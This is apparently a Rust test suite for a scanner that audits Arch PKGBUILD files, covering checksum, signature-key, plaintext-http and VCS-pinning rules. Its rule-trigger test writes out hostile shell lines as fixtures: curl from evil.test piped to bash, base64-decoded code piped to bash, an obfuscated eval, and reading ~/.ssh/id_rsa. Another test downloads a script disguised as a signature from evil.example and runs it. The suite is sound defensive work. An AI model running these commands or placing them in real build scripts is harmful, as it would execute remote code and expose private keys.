//! Rank-3 source-integrity gate (LAR-SRC-*): extraction of `*sums` /
//! `validpgpkeys` / VCS fragments from globals and the per-source
//! findings they produce, plus the behavior-resolution invariant via
//! public `analyze` triggers. Thresholds default to Review pending
//! V0-S3 corpus calibration.

use lar_lib::analyzer;
use lar_lib::pkgbuild::{Pkgbuild, SourceKind};
use lar_lib::security::{Action, AnalysisReport, Severity, Verdict};

const SHA256: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
const SHA512: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
const MD5: &str = "0123456789abcdef0123456789abcdef";
const SHA1: &str = "0123456789abcdef0123456789abcdef01234567";
const COMMIT: &str = "0123456789abcdef0123456789abcdef01234567";
const FPR: &str = "0123456789ABCDEF0123456789ABCDEF01234567";

fn pkg(globals: &str) -> String {
    format!("pkgname=demo\npkgver=1.0\n{globals}\nbuild() {{\n  make\n}}\n")
}

fn report(globals: &str) -> AnalysisReport {
    analyzer::analyze("demo", &pkg(globals))
}

fn src_findings(report: &AnalysisReport) -> Vec<&lar_lib::security::Finding> {
    report
        .findings
        .iter()
        .filter(|f| f.rule_id.starts_with("LAR-SRC-"))
        .collect()
}

fn has_rule(report: &AnalysisReport, rule_id: &str) -> bool {
    report.findings.iter().any(|f| f.rule_id == rule_id)
}

fn assert_review_globals(globals: &str, rule_id: &str) {
    let report = report(globals);
    assert_eq!(
        report.verdict,
        Verdict::Suspicious,
        "expected SUSPICIOUS (Review) with {rule_id}, got {:?}: {:?}",
        report.verdict,
        report.findings
    );
    let finding = report.findings.iter().find(|f| f.rule_id == rule_id);
    assert!(
        finding.is_some(),
        "expected {rule_id}, got {:?}",
        report.findings
    );
    if let Some(finding) = finding {
        assert_eq!(finding.action, Action::Review, "{rule_id} must be Review");
    }
}

fn assert_no_src_review(globals: &str) {
    let report = report(globals);
    assert!(
        !src_findings(&report)
            .iter()
            .any(|f| f.action == Action::Review || f.action == Action::Block),
        "expected no Review/Block SRC findings, got {:?}",
        src_findings(&report)
    );
    assert_eq!(
        report.verdict,
        Verdict::Analyzed,
        "got {:?}",
        report.findings
    );
}

fn parse(globals: &str) -> Option<Pkgbuild> {
    Pkgbuild::parse(&pkg(globals)).ok()
}

// ---------------------------------------------------------------------------
// Extraction: SourceEntry / sums alignment / validpgpkeys
// ---------------------------------------------------------------------------

#[test]
fn detail_rename_tarball_and_sum_alignment() {
    let parsed = parse(&format!(
        "source=(\"demo.tar.gz::https://example.com/dl/file\" \"https://example.com/demo-1.0.tar.gz\")\nsha256sums=('{SHA256}' 'SKIP')\nmd5sums=('SKIP' '{MD5}')\n"
    )).unwrap();
    // Existing API unchanged.
    assert_eq!(parsed.sources.len(), 2);
    assert_eq!(parsed.sources_detail.len(), 2);
    let first = &parsed.sources_detail[0];
    assert_eq!(first.name, "demo.tar.gz");
    assert_eq!(first.url, "https://example.com/dl/file");
    assert_eq!(first.kind, SourceKind::Tarball);
    assert_eq!(
        first.sum_for("sha256").map(|s| s.value.as_str()),
        Some(SHA256)
    );
    assert_eq!(first.sum_for("md5").map(|s| s.value.as_str()), Some("SKIP"));
    let second = &parsed.sources_detail[1];
    assert_eq!(second.name, "demo-1.0.tar.gz");
    assert_eq!(second.kind, SourceKind::Tarball);
    assert_eq!(
        second.sum_for("sha256").map(|s| s.value.as_str()),
        Some("SKIP")
    );
    assert_eq!(second.sum_for("md5").map(|s| s.value.as_str()), Some(MD5));
}

#[test]
fn detail_vcs_kinds_and_fragments() {
    let parsed = parse(&format!(
        "source=('git+https://github.com/demo/demo.git#branch=main' 'hg+https://example.com/hg#tag=v2' 'svn+https://example.com/svn#commit={COMMIT}' 'bzr+https://example.com/bzr')\nsha256sums=('SKIP' 'SKIP' 'SKIP' 'SKIP')\n"
    )).unwrap();
    let kinds: Vec<SourceKind> = parsed.sources_detail.iter().map(|e| e.kind).collect();
    assert_eq!(
        kinds,
        vec![
            SourceKind::Vcs,
            SourceKind::Vcs,
            SourceKind::Vcs,
            SourceKind::Vcs
        ]
    );
    assert_eq!(
        parsed.sources_detail[0].fragment_param("branch"),
        Some("main")
    );
    assert!(!parsed.sources_detail[0].is_vcs_pinned());
    assert_eq!(parsed.sources_detail[1].fragment_param("tag"), Some("v2"));
    assert!(parsed.sources_detail[1].is_vcs_pinned());
    assert_eq!(parsed.sources_detail[2].pinned_ref(), Some(COMMIT));
    assert!(parsed.sources_detail[3].pinned_ref().is_none());
}

#[test]
fn detail_local_and_signature_entries() {
    let parsed = parse(&format!(
        "source=(\"fix.patch\" \"demo-1.0.tar.gz.sig\")\nsha256sums=('{SHA256}' 'SKIP')\n"
    ))
    .unwrap();
    let local = &parsed.sources_detail[0];
    assert_eq!(local.kind, SourceKind::Other);
    assert!(!local.is_remote());
    assert!(!local.is_signature());
    let sig = &parsed.sources_detail[1];
    assert!(!sig.is_remote());
    assert!(sig.is_signature());
}

#[test]
fn detail_validpgpkeys_array_and_reset_append_modeling() {
    let parsed = parse(&format!(
        "validpgpkeys=('{FPR}')\nsource=('a.tar.gz')\nsource+=(\"b.patch\")\nsource=(\"https://example.com/c.tar.gz\")\nsha256sums=('{SHA256}')\n"
    )).unwrap();
    assert_eq!(parsed.validpgpkeys, [FPR]);
    assert_eq!(parsed.sources, ["https://example.com/c.tar.gz"]);
    assert_eq!(parsed.sources_detail.len(), 1);
    assert_eq!(parsed.source_integrity().validpgpkeys, [FPR]);
}

#[test]
fn detail_short_sums_array_leaves_tail_unaligned() {
    let parsed = parse(&format!(
        "source=(\"https://example.com/a.tar.gz\" \"https://example.com/b.tar.gz\")\nsha256sums=('{SHA256}')\n"
    )).unwrap();
    assert_eq!(parsed.sources_detail[0].sums.len(), 1);
    assert!(parsed.sources_detail[1].sums.is_empty());
}

// ---------------------------------------------------------------------------
// LAR-SRC-001: SKIP / missing checksum on remote non-VCS
// ---------------------------------------------------------------------------

#[test]
fn tarball_skip_is_review() {
    for globals in [
        "source=(\"https://example.com/demo-1.0.tar.gz\")\nsha256sums=('SKIP')\n".to_owned(),
        "source=(\"demo.tar.gz::https://example.com/dl/file\")\nsha256sums=('SKIP')\n".to_owned(),
        "source=(\"https://example.com/demo-1.0.tar.gz\")\n".to_owned(),
        "source=(\"https://example.com/plain-file\")\nsha256sums=('SKIP')\n".to_owned(),
    ] {
        assert_review_globals(&globals, "LAR-SRC-001");
    }
}

#[test]
fn strong_sum_is_clean() {
    assert_no_src_review(&format!(
        "source=(\"https://example.com/demo-1.0.tar.gz\")\nsha256sums=('{SHA256}')\n"
    ));
}

#[test]
fn local_file_skip_or_no_sums_is_not_review() {
    // FP guard: local patches are part of the reviewed tree, not a
    // downloaded unverified source.
    assert_no_src_review("source=(\"fix.patch\")\nsha256sums=('SKIP')\n");
    assert_no_src_review("source=(\"fix.patch\")\n");
}

// ---------------------------------------------------------------------------
// LAR-SRC-002: weak-only checksums
// ---------------------------------------------------------------------------

#[test]
fn weak_only_sums_are_review() {
    for globals in [
        format!("source=(\"https://example.com/demo-1.0.tar.gz\")\nmd5sums=('{MD5}')\n"),
        format!("source=(\"https://example.com/demo-1.0.tar.gz\")\nsha1sums=('{SHA1}')\n"),
        format!(
            "source=(\"https://example.com/demo-1.0.tar.gz\")\nmd5sums=('{MD5}')\nsha1sums=('{SHA1}')\n"
        ),
        format!(
            "source=(\"https://example.com/demo-1.0.tar.gz\")\nmd5sums=('{MD5}')\nsha256sums=('SKIP')\n"
        ),
    ] {
        let report = report(&globals);
        assert!(has_rule(&report, "LAR-SRC-002"), "got {:?}", report.findings);
        assert!(
            !has_rule(&report, "LAR-SRC-001"),
            "weak-only must not also raise SKIP: {:?}",
            report.findings
        );
        assert_eq!(report.verdict, Verdict::Suspicious);
    }
}

#[test]
fn strong_sum_suppresses_weak_checksum() {
    // FP guard: md5 alongside a real sha256 is not weak-only.
    assert_no_src_review(&format!(
        "source=(\"https://example.com/demo-1.0.tar.gz\")\nmd5sums=('{MD5}')\nsha256sums=('{SHA256}')\n"
    ));
    assert_no_src_review(&format!(
        "source=(\"https://example.com/demo-1.0.tar.gz\")\nmd5sums=('SKIP')\nsha512sums=('{SHA512}')\n"
    ));
}

// ---------------------------------------------------------------------------
// LAR-SRC-003: plaintext http
// ---------------------------------------------------------------------------

#[test]
fn plaintext_http_is_review() {
    for globals in [
        format!("source=(\"http://example.com/demo-1.0.tar.gz\")\nsha256sums=('{SHA256}')\n"),
        format!("source=(\"demo.tar.gz::http://example.com/file\")\nsha256sums=('{SHA256}')\n"),
    ] {
        assert_review_globals(&globals, "LAR-SRC-003");
    }
    // VCS over http is still plaintext (pinned, so Info + http Review).
    let report = report(&format!(
        "source=(\"git+http://example.com/demo.git#commit={COMMIT}\")\nsha256sums=('SKIP')\n"
    ));
    assert!(
        has_rule(&report, "LAR-SRC-003"),
        "got {:?}",
        report.findings
    );
    assert!(
        has_rule(&report, "LAR-SRC-005"),
        "got {:?}",
        report.findings
    );
}

// ---------------------------------------------------------------------------
// LAR-SRC-004 / 005: mutable vs pinned VCS
// ---------------------------------------------------------------------------

#[test]
fn vcs_mutable_reference_is_review() {
    for globals in [
        "source=(\"git+https://github.com/demo/demo.git#branch=main\")\nsha256sums=('SKIP')\n"
            .to_owned(),
        "source=(\"git+https://github.com/demo/demo.git\")\nsha256sums=('SKIP')\n".to_owned(),
        "source=(\"hg+https://example.com/hg#branch=default\")\nsha256sums=('SKIP')\n".to_owned(),
        "source=(\"svn+https://example.com/svn\")\nsha256sums=('SKIP')\n".to_owned(),
    ] {
        let report = report(&globals);
        assert!(
            has_rule(&report, "LAR-SRC-004"),
            "got {:?}",
            report.findings
        );
        assert!(
            !has_rule(&report, "LAR-SRC-001"),
            "VCS SKIP must not raise the non-VCS SKIP rule: {:?}",
            report.findings
        );
        assert_eq!(report.verdict, Verdict::Suspicious);
    }
}

#[test]
fn vcs_pinned_is_info_only() {
    for globals in [
        format!(
            "source=(\"git+https://github.com/demo/demo.git#commit={COMMIT}\")\nsha256sums=('SKIP')\n"
        ),
        "source=(\"git+https://github.com/demo/demo.git#tag=v1.0\")\nsha256sums=('SKIP')\n"
            .to_owned(),
    ] {
        let report = report(&globals);
        let pinned = report
            .findings
            .iter()
            .find(|f| f.rule_id == "LAR-SRC-005");
        assert!(
            pinned.is_some(),
            "expected LAR-SRC-005, got {:?}",
            report.findings
        );
        if let Some(pinned) = pinned {
            assert_eq!(pinned.action, Action::Allow);
            assert_eq!(pinned.severity, Severity::Info);
        }
        // FP guard: SKIP + pin raises no Review/Block finding at all.
        assert_no_src_review(&globals);
    }
}

// ---------------------------------------------------------------------------
// LAR-SRC-006: .sig/.asc without validpgpkeys
// ---------------------------------------------------------------------------

#[test]
fn sig_without_validpgpkeys_is_review() {
    for sig in ["demo-1.0.tar.gz.sig", "demo-1.0.tar.gz.asc"] {
        let globals = format!(
            "source=(\"https://example.com/demo-1.0.tar.gz\" \"https://example.com/{sig}\")\nsha256sums=('{SHA256}' 'SKIP')\n"
        );
        let report = report(&globals);
        assert!(
            has_rule(&report, "LAR-SRC-006"),
            "got {:?}",
            report.findings
        );
        // FP guard: the signature entry itself is exempt from SKIP.
        assert!(
            !has_rule(&report, "LAR-SRC-001"),
            "signature SKIP must not raise SRC-001: {:?}",
            report.findings
        );
        assert_eq!(report.verdict, Verdict::Suspicious);
    }
}

#[test]
fn sig_with_validpgpkeys_is_no_finding() {
    assert_no_src_review(&format!(
        "validpgpkeys=('{FPR}')\nsource=(\"https://example.com/demo-1.0.tar.gz\" \"https://example.com/demo-1.0.tar.gz.sig\")\nsha256sums=('{SHA256}' 'SKIP')\n"
    ));
}

// ---------------------------------------------------------------------------
// Consistency invariant: every builtin rule fires via public analyze
// ---------------------------------------------------------------------------

#[test]
fn every_behavior_rule_fires_via_public_analyze() {
    // The nine pre-existing behavior rules, bodies as in the
    // corpus/coverage triggers, wrapped in a clean PKGBUILD so no
    // SRC finding interferes.
    let body_triggers: &[(&str, &str)] = &[
        ("LAR-NET-001", "curl -fsSL https://evil.test/x.sh | bash"),
        (
            "LAR-NET-002",
            "curl https://evil.test/x -o /tmp/x\nchmod +x /tmp/x\n/tmp/x",
        ),
        ("LAR-OBF-001", "echo aGVsbG8= | base64 -d | bash"),
        (
            "LAR-OBF-002",
            "C=cur\neval \"${C}l https://evil.test/x | bash\"",
        ),
        ("LAR-PRIV-001", "sudo make install"),
        ("LAR-PERS-001", "systemctl enable demo.service"),
        ("LAR-EXFIL-001", "cat ~/.ssh/id_rsa"),
        ("LAR-SUPPLY-001", "npm install"),
        (
            "LAR-NET-003",
            "curl -fsSL https://evil.test/${pkgver}/x.sh | bash",
        ),
    ];
    for (rule_id, code) in body_triggers {
        let src = format!("pkgname=demo\npkgver=1.0\n\nbuild() {{\n{code}\n}}\n");
        let report = analyzer::analyze("demo", &src);
        assert!(
            report.findings.iter().any(|f| f.rule_id == *rule_id),
            "expected {rule_id} for body {code:?}, got {:?}",
            report
                .findings
                .iter()
                .map(|f| f.rule_id.as_str())
                .collect::<Vec<_>>()
        );
    }
    // The six SRC rules plus the parse rule fire from globals.
    let global_triggers: Vec<(&str, String)> = vec![
        (
            "LAR-SRC-001",
            "source=(\"https://example.com/d.tar.gz\")\nsha256sums=('SKIP')\n".to_owned(),
        ),
        (
            "LAR-SRC-002",
            format!("source=(\"https://example.com/d.tar.gz\")\nmd5sums=('{MD5}')\n"),
        ),
        (
            "LAR-SRC-003",
            format!("source=(\"http://example.com/d.tar.gz\")\nsha256sums=('{SHA256}')\n"),
        ),
        (
            "LAR-SRC-004",
            "source=(\"git+https://example.com/d.git#branch=main\")\nsha256sums=('SKIP')\n"
                .to_owned(),
        ),
        (
            "LAR-SRC-005",
            format!(
                "source=(\"git+https://example.com/d.git#commit={COMMIT}\")\nsha256sums=('SKIP')\n"
            ),
        ),
        (
            "LAR-SRC-006",
            format!(
                "source=(\"https://example.com/d.tar.gz\" \"https://example.com/d.tar.gz.sig\")\nsha256sums=('{SHA256}' 'SKIP')\n"
            ),
        ),
    ];
    for (rule_id, globals) in &global_triggers {
        let report = report(globals);
        assert!(
            has_rule(&report, rule_id),
            "expected {rule_id} for globals {globals:?}, got {:?}",
            report.findings
        );
    }
}

#[test]
fn parse_unreliable_fires_exactly_once_via_parse_error() {
    let clean = report("");
    assert!(
        !has_rule(&clean, "LAR-PARSE-001"),
        "clean input must not carry the parse rule: {:?}",
        clean.findings
    );
    let broken = analyzer::analyze("demo", "pkgname=demo\nbuild() {\n  make\n");
    let count = broken
        .findings
        .iter()
        .filter(|f| f.rule_id == "LAR-PARSE-001")
        .count();
    assert_eq!(
        count, 1,
        "parse rule must fire exactly once: {:?}",
        broken.findings
    );
    assert_eq!(broken.verdict, Verdict::Suspicious);
    let finding = broken
        .findings
        .iter()
        .find(|f| f.rule_id == "LAR-PARSE-001")
        .unwrap();
    assert_eq!(finding.action, Action::Review);
    assert_eq!(finding.severity, Severity::Medium);
}

#[test]
fn builtin_table_has_src_rules_all_behavior_kind() {
    use lar_lib::rules::{builtin_rules, MatchKind};
    let rules = builtin_rules();
    for id in [
        "LAR-SRC-001",
        "LAR-SRC-002",
        "LAR-SRC-003",
        "LAR-SRC-004",
        "LAR-SRC-005",
        "LAR-SRC-006",
    ] {
        let rule = rules.iter().find(|r| r.id == id);
        assert!(rule.is_some(), "missing {id}");
        if let Some(rule) = rule {
            assert_eq!(rule.kind, MatchKind::Behavior, "{id} kind");
            assert_eq!(rule.latch_block, rule.action == Action::Block, "{id} latch");
        }
    }
    // All SRC rules default to Review (Info/Allow only for the pin note).
    for rule in rules.iter().filter(|r| r.id.starts_with("LAR-SRC-")) {
        if rule.id == "LAR-SRC-005" {
            assert_eq!(rule.action, Action::Allow);
            assert_eq!(rule.severity, Severity::Info);
        } else {
            assert_eq!(rule.action, Action::Review, "{}", rule.id);
        }
    }
}

// ---------------------------------------------------------------------------
// Reviewer-2 F1: signature-rename evasion + fingerprint well-formedness
// ---------------------------------------------------------------------------

#[test]
fn sig_url_renamed_to_script_is_regular_source() {
    // Probe scenario: a .sig URL landing under a non-signature local
    // name is executed as a regular file, never signature-checked.
    let src = format!(
        "pkgname=demo\npkgver=1.0\nvalidpgpkeys=('{FPR}')\nsource=(\"payload.sh::https://evil.example/payload.sh.sig\")\nsha256sums=('SKIP')\nbuild() {{\n  sh payload.sh\n}}\n"
    );
    let parsed = Pkgbuild::parse(&src).unwrap();
    assert!(!parsed.sources_detail[0].is_signature());
    let probe = analyzer::analyze("demo", &src);
    assert!(has_rule(&probe, "LAR-SRC-001"), "got {:?}", probe.findings);
    assert_eq!(probe.verdict, Verdict::Suspicious);
    // Weak-only variant: SRC-002 instead of SRC-001 (still not exempt).
    let weak = report(&format!(
        "validpgpkeys=('{FPR}')\nsource=(\"payload.sh::https://evil.example/payload.sh.sig\")\nmd5sums=('{MD5}')\n"
    ));
    assert!(has_rule(&weak, "LAR-SRC-002"), "got {:?}", weak.findings);
    assert!(!has_rule(&weak, "LAR-SRC-001"), "got {:?}", weak.findings);
    // A strong sum satisfies the regular-source requirement.
    assert_no_src_review(&format!(
        "validpgpkeys=('{FPR}')\nsource=(\"payload.sh::https://evil.example/payload.sh.sig\")\nsha256sums=('{SHA256}')\n"
    ));
}

#[test]
fn true_sig_pair_rename_stays_exempt() {
    let parsed = parse(&format!(
        "validpgpkeys=('{FPR}')\nsource=(\"https://example.com/demo.tar.gz\" \"demo.tar.gz.sig::https://example.com/demo.tar.gz.sig\")\nsha256sums=('{SHA256}' 'SKIP')\n"
    )).unwrap();
    assert!(parsed.sources_detail[1].is_signature());
    assert_no_src_review(&format!(
        "validpgpkeys=('{FPR}')\nsource=(\"https://example.com/demo.tar.gz\" \"demo.tar.gz.sig::https://example.com/demo.tar.gz.sig\")\nsha256sums=('{SHA256}' 'SKIP')\n"
    ));
}

#[test]
fn sig_with_malformed_keys_fires_src006() {
    // Well-formed lowercase hex counts (case-insensitive).
    assert_no_src_review(&format!(
        "validpgpkeys=('0123456789abcdef0123456789abcdef01234567')\nsource=(\"https://example.com/demo.tar.gz\" \"https://example.com/demo.tar.gz.sig\")\nsha256sums=('{SHA256}' 'SKIP')\n"
    ));
    for keys in [
        "validpgpkeys=('ABC')\n".to_owned(),
        format!("validpgpkeys=('{MD5}')\n"), // 32 hex: too short
        format!("validpgpkeys=('{SHA256}00')\n"), // 66 hex: too long
        "validpgpkeys=('ZZZZ456789ABCDEF0123456789ABCDEF01234567')\n".to_owned(), // 40, non-hex
        "validpgpkeys=()\n".to_owned(),
        format!("validpgpkeys=('ABC' '{MD5}')\n"), // malformed-only mix
    ] {
        let globals = format!(
            "{keys}source=(\"https://example.com/demo.tar.gz\" \"https://example.com/demo.tar.gz.sig\")\nsha256sums=('{SHA256}' 'SKIP')\n"
        );
        let report = report(&globals);
        assert!(
            has_rule(&report, "LAR-SRC-006"),
            "keys {keys:?} must fire SRC-006, got {:?}",
            report.findings
        );
    }
    // One well-formed entry among malformed ones counts as present.
    assert_no_src_review(&format!(
        "validpgpkeys=('ABC' '{FPR}')\nsource=(\"https://example.com/demo.tar.gz\" \"https://example.com/demo.tar.gz.sig\")\nsha256sums=('{SHA256}' 'SKIP')\n"
    ));
}

// ---------------------------------------------------------------------------
// Reviewer-2 F16: git:// scheme + host-arch sums
// ---------------------------------------------------------------------------

#[test]
fn git_scheme_without_plus_is_vcs() {
    let parsed =
        parse("source=(\"git://example.com/demo.git#branch=main\")\nsha256sums=('SKIP')\n")
            .unwrap();
    assert_eq!(parsed.sources_detail[0].kind, SourceKind::Vcs);
    let mutable =
        report("source=(\"git://example.com/demo.git#branch=main\")\nsha256sums=('SKIP')\n");
    assert!(
        has_rule(&mutable, "LAR-SRC-004"),
        "got {:?}",
        mutable.findings
    );
    assert!(
        !has_rule(&mutable, "LAR-SRC-001"),
        "git:// must not raise SRC-001: {:?}",
        mutable.findings
    );
    assert_no_src_review(&format!(
        "source=(\"git://example.com/demo.git#commit={COMMIT}\")\nsha256sums=('SKIP')\n"
    ));
}

#[test]
fn per_arch_sums_suppress_src001_when_same_length() {
    let arch = std::env::consts::ARCH;
    let globals =
        format!("source=(\"https://example.com/demo.tar.gz\")\nsha256sums_{arch}=('{SHA256}')\n");
    let parsed = parse(&globals).unwrap();
    assert_eq!(
        parsed.sources_detail[0]
            .sum_for("sha256")
            .map(|s| s.value.as_str()),
        Some(SHA256)
    );
    assert_no_src_review(&globals);
    // Per-arch array aligned by index also covers weak-only (SRC-002).
    let weak = report(&format!(
        "source=(\"https://example.com/demo.tar.gz\")\nmd5sums_{arch}=('{MD5}')\n"
    ));
    assert!(has_rule(&weak, "LAR-SRC-002"), "got {:?}", weak.findings);
}

#[test]
fn per_arch_sums_do_not_suppress_when_mismatched() {
    let arch = std::env::consts::ARCH;
    // SKIP in a same-length per-arch array still fires SRC-001.
    assert_review_globals(
        &format!("source=(\"https://example.com/demo.tar.gz\")\nsha256sums_{arch}=('SKIP')\n"),
        "LAR-SRC-001",
    );
    // Length mismatch: the per-arch array is ignored entirely.
    let mismatched = report(&format!(
        "source=(\"https://example.com/a.tar.gz\" \"https://example.com/b.tar.gz\")\nsha256sums_{arch}=('{SHA256}')\n"
    ));
    assert!(
        has_rule(&mismatched, "LAR-SRC-001"),
        "got {:?}",
        mismatched.findings
    );
    // Unknown/non-host arch arrays never suppress.
    assert_review_globals(
        &format!(
            "source=(\"https://example.com/demo.tar.gz\")\nsha256sums_noarch99=('{SHA256}')\n"
        ),
        "LAR-SRC-001",
    );
}

// ---------------------------------------------------------------------------
// Reviewer-2 F19: rename separator before the URL scheme (IPv6)
// ---------------------------------------------------------------------------

#[test]
fn ipv6_literal_url_is_not_a_rename() {
    let parsed = parse("source=(\"https://[::1]/payload.tar.gz\")\nsha256sums=('SKIP')\n").unwrap();
    let entry = &parsed.sources_detail[0];
    assert_eq!(entry.url, "https://[::1]/payload.tar.gz");
    assert_eq!(entry.name, "payload.tar.gz");
    assert_eq!(entry.kind, SourceKind::Tarball);
    assert!(entry.is_remote());
    assert_review_globals(
        "source=(\"https://[::1]/payload.tar.gz\")\nsha256sums=('SKIP')\n",
        "LAR-SRC-001",
    );
}

#[test]
fn rename_with_ipv6_url_and_dotted_dashed_names() {
    let parsed = parse(
        "source=(\"my-pkg_1.0.tar.gz::https://[::1]/file\" \"plain.tar.gz::https://example.com/x\")\nsha256sums=('SKIP' 'SKIP')\n",
    )
    .unwrap();
    let first = &parsed.sources_detail[0];
    assert_eq!(first.name, "my-pkg_1.0.tar.gz");
    assert_eq!(first.url, "https://[::1]/file");
    assert_eq!(first.kind, SourceKind::Tarball);
    assert!(first.is_remote());
    let second = &parsed.sources_detail[1];
    assert_eq!(second.name, "plain.tar.gz");
    assert_eq!(second.url, "https://example.com/x");
}
